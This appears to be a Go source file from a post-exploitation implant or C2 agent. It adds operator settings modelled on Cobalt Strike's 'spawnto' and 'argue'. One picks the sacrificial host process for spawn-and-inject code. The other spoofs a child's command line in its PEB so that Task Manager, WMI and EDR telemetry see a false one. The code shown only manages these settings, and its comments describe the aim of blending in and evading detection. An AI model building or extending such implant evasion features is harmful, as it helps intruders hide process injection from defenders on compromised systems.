//go:build linux || windows || darwin
// +build linux windows darwin

package main

import (
	"strings"
	"sync"
)

// Operator-controlled spawn settings, the equivalent of Cobalt Strike's
// `spawnto` and `argue`.
//
// spawnto names the process image used as the sacrificial host for
// spawn-and-inject techniques. It exists per task (`spawn` already takes a
// target) but was not settable as a session default: every hollow/spawn call
// fell back to a random host from a fixed pool, so an operator could not keep a
// host that blends into the target's baseline.
//
// argue rewrites the command line a child would expose in PEB->ProcessParameters
// (and therefore in Task Manager, WMI Win32_Process and EDR process telemetry)
// while CreateProcess still executes the real image. It is a post-create PEB
// write, so it needs the (already suspended) child.
var (
	spawnMu      sync.RWMutex
	spawnToImage string
	argueLine    string
)

// spawnTargetOrDefault resolves the image a spawn-style injection should use:
// the per-task target when given, else the session's spawnto, else the caller's
// random-host pool (empty string).
func spawnTargetOrDefault(taskTarget string) string {
	if t := strings.TrimSpace(taskTarget); t != "" {
		return t
	}
	spawnMu.RLock()
	defer spawnMu.RUnlock()
	return spawnToImage
}

// spawnImageFor is the whole decision, in one place: the operator's per-task
// target, else the session spawnto, else the platform's historical default.
// Each OS's spawnProcess used to repeat this ladder inline, and two of those
// copies were unreachable because their callers pre-filled a default first.
func spawnImageFor(taskTarget, platformDefault string) string {
	if exe := spawnTargetOrDefault(taskTarget); exe != "" {
		return exe
	}
	return platformDefault
}

// argueSupported reports whether this build can actually rewrite a child's
// command line. Only the Windows agent has the PEB write (argue_windows.go), so
// `set_argue` everywhere else must say so instead of storing a value that
// nothing reads. Set in the per-OS file next to that implementation.

// currentArgue returns the argument line to plant in a child's PEB, or "" when
// argue is disabled.
func currentArgue() string {
	spawnMu.RLock()
	defer spawnMu.RUnlock()
	return argueLine
}

func setSpawnTo(image string) {
	spawnMu.Lock()
	defer spawnMu.Unlock()
	spawnToImage = strings.TrimSpace(image)
}

func setArgue(line string) {
	spawnMu.Lock()
	defer spawnMu.Unlock()
	argueLine = line
}

// decaySpawnHosts is the documented fallback ladder: an operator-supplied image
// that does not exist must not silently disable injection, so callers prepend it
// to the default pool. Empty entries are dropped so an unset spawnto keeps the
// pool unchanged.
func decaySpawnHosts(primary string, pool []string) []string {
	primary = strings.TrimSpace(primary)
	if primary == "" {
		return pool
	}
	out := make([]string, 0, len(pool)+1)
	out = append(out, primary)
	for _, h := range pool {
		if h == primary {
			continue
		}
		out = append(out, h)
	}
	return out
}
